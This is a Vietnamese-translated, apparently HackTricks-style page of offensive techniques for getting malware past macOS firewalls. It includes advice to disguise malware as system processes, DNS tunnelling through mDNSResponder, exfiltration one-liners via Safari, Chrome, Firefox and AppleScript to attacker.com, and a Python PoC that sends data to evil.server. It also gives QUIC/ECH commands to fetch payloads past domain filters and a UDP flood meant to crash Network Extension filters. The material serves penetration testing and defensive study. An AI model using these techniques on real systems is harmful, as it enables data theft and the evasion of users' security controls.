# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>macOS: Vượt qua tường lửa

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Các kỹ thuật đã được xác nhận

Các kỹ thuật sau đây đã được xác nhận là có hiệu quả trên một số ứng dụng tường lửa macOS.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Lợi dụng tên trong danh sách cho phép

- Ví dụ: đặt tên phần mềm độc hại theo tên các tiến trình macOS phổ biến như **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Nhấp chuột giả lập

- Nếu tường lửa yêu cầu người dùng cấp quyền, hãy khiến phần mềm độc hại **nhấp vào Cho phép**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Sử dụng các tệp nhị phân được Apple ký**

- Chẳng hạn như **`curl`**, cùng với các công cụ khác như **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Các tên miền Apple phổ biến

Tường lửa có thể cho phép kết nối đến các tên miền Apple phổ biến như **`apple.com`** hoặc **`icloud.com`**. iCloud cũng có thể được dùng làm C2.

### <span class="translation-source-anchor" id="generic-bypass"></span>Cách vượt qua tường lửa chung

Một số ý tưởng để thử vượt qua tường lửa

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Kiểm tra lưu lượng được cho phép

Biết lưu lượng nào được cho phép sẽ giúp bạn xác định các tên miền có thể nằm trong danh sách cho phép hoặc những ứng dụng được phép truy cập chúng

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Lợi dụng DNS

Trên macOS, một tiến trình **không** tự giao tiếp với máy chủ DNS. Việc phân giải tên được chuyển tiếp qua **XPC** bởi **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), một daemon hệ thống do Apple ký. Vì vậy, mọi truy vấn trên máy đều rời khỏi máy dưới dạng lưu lượng **từ `mDNSResponder`** thay vì từ tiến trình cần truy vấn. Do đó, tường lửa thường mặc nhiên tin cậy daemon này — chặn nó sẽ làm hỏng việc phân giải tên trên toàn hệ thống.<sup>[[1]](#references)</sup>

Điều này khiến DNS trở thành một kênh vẫn hoạt động ngay cả khi tường lửa chặn các socket riêng của phần mềm độc hại:<sup>[[1]](#references)</sup>

1. Phần mềm độc hại cố kết nối đến `evil.com`. Kết nối ra ngoài **riêng** của nó bị tường lửa kiểm tra và **chặn**.
2. Thay vào đó, phần mềm độc hại yêu cầu `mDNSResponder` **phân giải** `evil.com` qua XPC.
3. Tường lửa kiểm tra truy vấn được tạo ra, nhận thấy trình phân giải được Apple ký đáng tin cậy là bên khởi tạo, rồi **cho phép truy vấn**.
4. Truy vấn đến được máy chủ DNS — và nếu kẻ tấn công vận hành máy chủ có thẩm quyền cho `evil.com`, họ kiểm soát cả hai đầu của quá trình trao đổi.

Vì kẻ tấn công sở hữu vùng đó nên không bao giờ cần đến "kết nối": dữ liệu được lén gửi ra trong **các nhãn được truy vấn** (ví dụ: `<encoded-chunk>.evil.com`) và lệnh được gửi về trong **các bản ghi trả lời** (TXT, A, CNAME…), đây là kiểu đào hầm DNS kinh điển chạy trên một tiến trình được đưa vào danh sách cho phép hoàn toàn.

Bất kỳ tiến trình không có đặc quyền nào cũng có thể điều khiển trực tiếp trình nền, đây là cách dễ dàng để xác nhận đường truyền đang mở:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Qua các ứng dụng trình duyệt

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Qua tiêm mã vào tiến trình

Nếu bạn có thể **tiêm mã vào một tiến trình** được phép kết nối với bất kỳ máy chủ nào, bạn có thể vượt qua các biện pháp bảo vệ của tường lửa:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Các lỗ hổng vượt qua tường lửa macOS gần đây (2023–2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Vượt qua bộ lọc nội dung web (Thời gian sử dụng) – **CVE-2024-44206**
Vào tháng 7 năm 2024, Apple đã vá một lỗi nghiêm trọng trong Safari/WebKit làm hỏng “Bộ lọc nội dung web” trên toàn hệ thống, được dùng trong tính năng kiểm soát của phụ huynh Thời gian sử dụng.
Một URI được tạo đặc biệt (ví dụ: có “://” được mã hóa URL hai lần) không được ACL của Thời gian sử dụng nhận diện nhưng lại được WebKit chấp nhận, khiến yêu cầu được gửi đi mà không qua lọc. Do đó, mọi tiến trình có thể mở URL (kể cả mã chạy trong hộp cát hoặc mã chưa được ký) đều có thể truy cập các miền bị người dùng hoặc hồ sơ MDM chặn rõ ràng.<sup>[[2]](#references)</sup>

Kiểm tra thực tế (trên hệ thống chưa được vá):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Lỗi sắp xếp thứ tự quy tắc Packet Filter (PF) trong các phiên bản macOS 14 “Sonoma” đầu tiên
Trong chu kỳ beta của macOS 14, Apple đã đưa vào một lỗi hồi quy trong trình bao bọc ở không gian người dùng quanh **`pfctl`**.
Các quy tắc được thêm bằng từ khóa `quick` (được nhiều công tắc ngắt VPN sử dụng) bị âm thầm bỏ qua, gây rò rỉ lưu lượng ngay cả khi giao diện đồ họa VPN/tường lửa báo *đã chặn*. Lỗi này được một số nhà cung cấp VPN xác nhận và đã được khắc phục trong RC 2 (bản dựng 23A344).<sup>[[6]](#references)</sup>

Kiểm tra rò rỉ nhanh:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Lạm dụng các dịch vụ trợ giúp do Apple ký (di sản – trước macOS 11.2)
Trước macOS 11.2, **`ContentFilterExclusionList`** cho phép khoảng 50 tệp nhị phân của Apple, chẳng hạn như **`nsurlsessiond`** và App Store, vượt qua mọi tường lửa lọc socket được triển khai bằng khung Network Extension (LuLu, Little Snitch, v.v.).
Phần mềm độc hại chỉ cần khởi chạy một tiến trình nằm trong danh sách loại trừ — hoặc tiêm mã vào đó — rồi chuyển đường hầm lưu lượng của chính nó qua socket đã được cho phép. Apple đã loại bỏ hoàn toàn danh sách loại trừ trong macOS 11.2, nhưng kỹ thuật này vẫn có liên quan trên các hệ thống không thể nâng cấp.<sup>[[3]](#references)</sup>

Ví dụ minh họa khái niệm (trước 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH để né bộ lọc miền của Network Extension (macOS 12 trở lên)
NEFilter Packet/Data Providers dựa vào SNI/ALPN trong TLS ClientHello. Với **HTTP/3 qua QUIC (UDP/443)** và **Encrypted Client Hello (ECH)** , SNI vẫn được mã hóa, NetExt không thể phân tích luồng, và các quy tắc tên máy chủ thường cho phép mặc định khi lỗi, khiến phần mềm độc hại truy cập được các miền bị chặn mà không cần đụng đến DNS.<sup>[[5]](#references)</sup>

PoC tối giản:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Nếu QUIC/ECH vẫn được bật, đây là một cách dễ dàng để né bộ lọc tên máy chủ.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Sự bất ổn của Network Extension trên macOS 15 “Sequoia” (2024–2025)
Các bản dựng 15.0/15.1 đầu tiên làm sập các bộ lọc **Network Extension** của bên thứ ba (LuLu, Little Snitch, Defender, SentinelOne, v.v.). Khi bộ lọc khởi động lại, macOS loại bỏ các quy tắc luồng của nó và nhiều sản phẩm mặc định cho phép lưu lượng khi gặp lỗi. Gửi dồn dập hàng nghìn luồng UDP ngắn đến bộ lọc (hoặc buộc dùng QUIC/ECH) có thể liên tục kích hoạt sự cố và tạo cơ hội cho C2/đánh cắp dữ liệu trong khi giao diện vẫn báo tường lửa đang chạy.<sup>[[4]](#references)</sup>

Cách tái hiện nhanh (máy thử nghiệm an toàn):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Mẹo sử dụng công cụ trên macOS hiện đại

1. Kiểm tra các quy tắc PF hiện tại do tường lửa có giao diện đồ họa tạo ra:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Liệt kê các tệp nhị phân đã có quyền *outgoing-network* (hữu ích để dùng ké):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Đăng ký bộ lọc nội dung Network Extension của riêng bạn bằng lập trình trong Objective-C/Swift.  
   Có một PoC tối giản không cần quyền root, chuyển tiếp các gói tin đến socket cục bộ, trong mã nguồn **LuLu** của Patrick Wardle.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [DEF CON 26 - Patrick Wardle - Lửa & Băng: Tạo và phá tường lửa macOS](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Lỗ hổng bỏ qua bộ lọc nội dung web của Apple cho phép truy cập không hạn chế vào nội dung bị chặn (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple loại bỏ tính năng macOS cho phép ứng dụng bỏ qua bảo mật tường lửa - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Sản phẩm an ninh mạng ngừng hoạt động sau bản cập nhật macOS Sequoia - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Dùng tính năng bảo vệ mạng để ngăn kết nối macOS đến các trang web độc hại - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Đã sửa lỗi tường lửa macOS 14 Sonoma! - Blog Mullvad VPN](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
